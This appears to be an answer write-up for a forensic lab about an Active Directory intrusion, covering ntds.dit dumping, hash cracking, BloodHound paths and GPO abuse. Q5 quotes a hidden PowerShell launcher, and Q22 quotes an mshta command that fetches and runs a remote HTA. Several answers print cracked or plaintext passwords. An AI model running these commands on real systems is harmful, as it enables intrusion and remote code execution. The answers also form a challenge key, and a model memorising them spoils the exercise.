# Operation Shadow Domain

**Q1:** `Connor Ball`

I dumped all users from `ntds.dit` to find the former employee's account, then read the display name:

![](../assets/rtr_365e872592.png)

I checked the `displayName` of the `cball` account:

![](../assets/rtr_1a985657bf.png)

**Q2:** `falloutboy`

I took the NT hash of `cball` from the `secretsdump` output and cracked it with `hashcat` + `rockyou`.

![](../assets/rtr_13068d9797.png)

![](../assets/rtr_b21ed3513e.png)

**Q3:** `19`

I read the attacker's full TCP scan results and counted the open ports.

![](../assets/rtr_7c59f91add.png)

**Q4:** `Office Share`

![](../assets/rtr_ee727d3545.png)

**Q5:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -Nop -sta -noni -w hidden wscript.exe MegaCorpServiceWorker.js`

![](../assets/rtr_4a4d7a8cf6.png)

**Q6:**

![](../assets/rtr_87e99beb37.png)

**Q7:** `SharpShooter`

![](../assets/rtr_410ad7ebbd.png)

**Q8:** `Sliver`

![](../assets/rtr_4db11aedac.png)

**Q9:** `SeImpersonatePrivilege`

![](../assets/rtr_9ed37b52ea.png)

![](../assets/rtr_0326dbf0f6.png)

**Q10:** `-c c:\windows\tasks\MegaCorpSync.exe`

![](../assets/rtr_7eb7d8c649.png)

**Q11:** `OSEP-Code-Snippets`

I ran `strings` on `MegaCorpSync.exe`.

![](../assets/rtr_f92ea2fff4.png)

**Q12:** `WS01`

I read the attacker's mimikatz log.

![](../assets/rtr_5292ce5d39.png)

**Q13:** `osmith`

![](../assets/rtr_88e8dd2f00.png)

**Q14:** `mtucker:LUmRfx9h22jhpEj`

The Q13 image already shows the requested info.

**Q15:** `Developers`

I imported the BloodHound JSON from the recon folder into BloodHound, then searched `memberOf` for user `mtucker`.

![](../assets/rtr_9173fab555.png)

**Q16:** `Developers,GenericAll,Engineers`

I checked First Degree Object Control from the Developers node.

![](../assets/rtr_8f9b601166.png)

**Q17:** `Administrators,Developers,Engineers`

After hovering over Engineers, the next hop is `MEGAPOLICY`. `MEGAPOLICY` gives Administrator access.

**Q18:** `Engineers,GenericWrite,MEGAPOLICY`

![](../assets/rtr_07e4436573.png)

**Q19:** `SharpGPOAbuse.exe`

![](../assets/rtr_fdbd75bf1f.png)

**Q20:** `Robbie Ooi`

*(The original PDF has no label for the next question, so it is shown here as Q21.)*

**Q21:** `rooi`

I used the same tool as Q1 but without grep, and found the suspected username `rooi`.

![](../assets/rtr_2816b6352d.png)

I read the `displayName` from `ntds`:

![](../assets/rtr_8919c94bfe.png)

**Q22:** `cmd /c 'mshta http://45.123.76.89/MEGACORP_DataSync.hta'`

![](../assets/rtr_550c1f892a.png)

![](../assets/rtr_ccac02825b.png)
